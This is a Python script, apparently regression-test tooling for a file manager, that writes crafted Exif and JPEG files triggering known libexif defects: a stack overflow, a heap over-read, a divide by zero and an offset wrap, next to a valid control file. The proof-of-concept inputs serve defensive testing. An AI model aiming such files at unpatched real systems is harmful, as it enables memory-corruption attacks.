# SPDX-FileCopyrightText: 2026 Tandem Commander contributors
# SPDX-License-Identifier: GPL-2.0-or-later
"""Crafted Exif inputs for the libexif defects the backlog item names.

Each input is written twice: as a bare Exif block ("Exif\\0\\0" + TIFF, what
EXIFGetInfo gets for a memory block) and wrapped in a minimal JPEG (SOI, APP1,
EOI - what EXIFGetInfoW reads from a file).

  rational_overflow   CVE-2012-2814 class: a RATIONAL tag with 60 components
                      fills value[256] and 'maxlen -= 2' wraps; strncat writes
                      past the end of the stack buffer
  xp_unterminated     CVE-2012-2813: XPTitle (UTF-16) without a terminating
                      0 - the converter reads past the entry's heap block
  nikon_lens_div0     CVE-2012-2837: Nikon maker note tag 0x0084 (lens) with
                      denominators 0 - integer divide by zero
  ifd_offset_wrap     feature 132's case: an IFD 0 offset near 4 GB (must be
                      refused without a read outside the data)
  control_plain       a valid block with the same tags and sane values (must
                      parse on every library)

usage: make_cve_inputs.py <output folder>
"""
import os
import struct
import sys


def ifd(entries, data_start, next_ifd=0):
    """entries: list of (tag, fmt, count, payload bytes). Returns (ifd bytes, data bytes);
    payloads over 4 bytes go to data placed at data_start (offsets from the TIFF start)."""
    out = struct.pack("<H", len(entries))
    data = b""
    for tag, fmt, count, payload in entries:
        if len(payload) <= 4:
            out += struct.pack("<HHI", tag, fmt, count) + payload.ljust(4, b"\0")
        else:
            out += struct.pack("<HHII", tag, fmt, count, data_start + len(data))
            data += payload
            if len(data) % 2:
                data += b"\0"
    out += struct.pack("<I", next_ifd)
    return out, data


def tiff(ifd0_entries, exif_entries=None):
    """A little-endian TIFF: IFD0 at 8, its data, then the Exif IFD and its data."""
    head = b"II*\0" + struct.pack("<I", 8)
    n0 = len(ifd0_entries) + (1 if exif_entries is not None else 0)
    ifd0_size = 2 + 12 * n0 + 4
    # first pass to learn the data size of IFD0
    entries0 = list(ifd0_entries)
    if exif_entries is not None:
        entries0.append((0x8769, 4, 1, struct.pack("<I", 0)))  # placeholder
    _, d0 = ifd(entries0, 8 + ifd0_size)
    exif_off = 8 + ifd0_size + len(d0)
    if exif_entries is not None:
        entries0[-1] = (0x8769, 4, 1, struct.pack("<I", exif_off))
    b0, d0 = ifd(entries0, 8 + ifd0_size)
    out = head + b0 + d0
    if exif_entries is not None:
        exif_size = 2 + 12 * len(exif_entries) + 4
        be, de = ifd(exif_entries, exif_off + exif_size)
        out += be + de
    return out


def rationals(pairs):
    return b"".join(struct.pack("<II", n, d) for n, d in pairs)


def nikon_v2_makernote(lens_pairs):
    # "Nikon\0" 0x02 0x10 0x00 0x00, then a TIFF header; offsets inside are from its "II"
    tiff_hdr = b"II*\0" + struct.pack("<I", 8)
    ifd_bytes = struct.pack("<H", 1)
    data_off = 8 + 2 + 12 + 4
    ifd_bytes += struct.pack("<HHII", 0x0084, 5, 4, data_off) + struct.pack("<I", 0)
    return b"Nikon\0\x02\x10\0\0" + tiff_hdr + ifd_bytes + rationals(lens_pairs)


def exif_block(t):
    return b"Exif\0\0" + t


def jpeg(block):
    app1 = b"\xFF\xE1" + struct.pack(">H", len(block) + 2) + block
    return b"\xFF\xD8" + app1 + b"\xFF\xD9"


def main():
    out = sys.argv[1]
    os.makedirs(out, exist_ok=True)
    make = (0x010F, 2, 6, b"NIKON\0")
    cases = {}
    # 60 components: "10/0" then "1/0" - after 51 of them 1 byte of the buffer is left,
    # ", " makes maxlen wrap and the next "1/0" is appended past value[255]
    cases["rational_overflow"] = tiff([make, (0x013F, 5, 60, rationals([(10, 0)] + [(1, 0)] * 59))])
    # XPTitle: 4 UTF-16 code units 'ABCD' with no terminating 0, BYTE format, 8 bytes
    cases["xp_unterminated"] = tiff([make, (0x9C9B, 1, 8, "ABCD".encode("utf-16-le"))])
    mn = nikon_v2_makernote([(1, 0), (1, 0), (1, 0), (1, 0)])
    cases["nikon_lens_div0"] = tiff([make], [(0x927C, 7, len(mn), mn)])
    mn_ok = nikon_v2_makernote([(180, 10), (550, 10), (35, 10), (56, 10)])
    cases["control_plain"] = tiff(
        [make, (0x013F, 5, 2, rationals([(64, 100), (33, 100)])), (0x9C9B, 1, 10, "ABCD".encode("utf-16-le") + b"\0\0")],
        [(0x927C, 7, len(mn_ok), mn_ok)],
    )
    # feature 132's case: the IFD 0 offset near 4 GB wrapped 'offset + 6 + 2' and the read of the
    # entry count went far outside the data (guarded locally since 132, upstream since 0.6.21)
    cases["ifd_offset_wrap"] = b"II*\0" + struct.pack("<I", 0xFFFFFFF8) + b"\0" * 32
    for name, t in cases.items():
        blk = exif_block(t)
        with open(os.path.join(out, name + ".exif"), "wb") as f:
            f.write(blk)
        with open(os.path.join(out, name + ".jpg"), "wb") as f:
            f.write(jpeg(blk))
        print(name, len(blk))


if __name__ == "__main__":
    main()
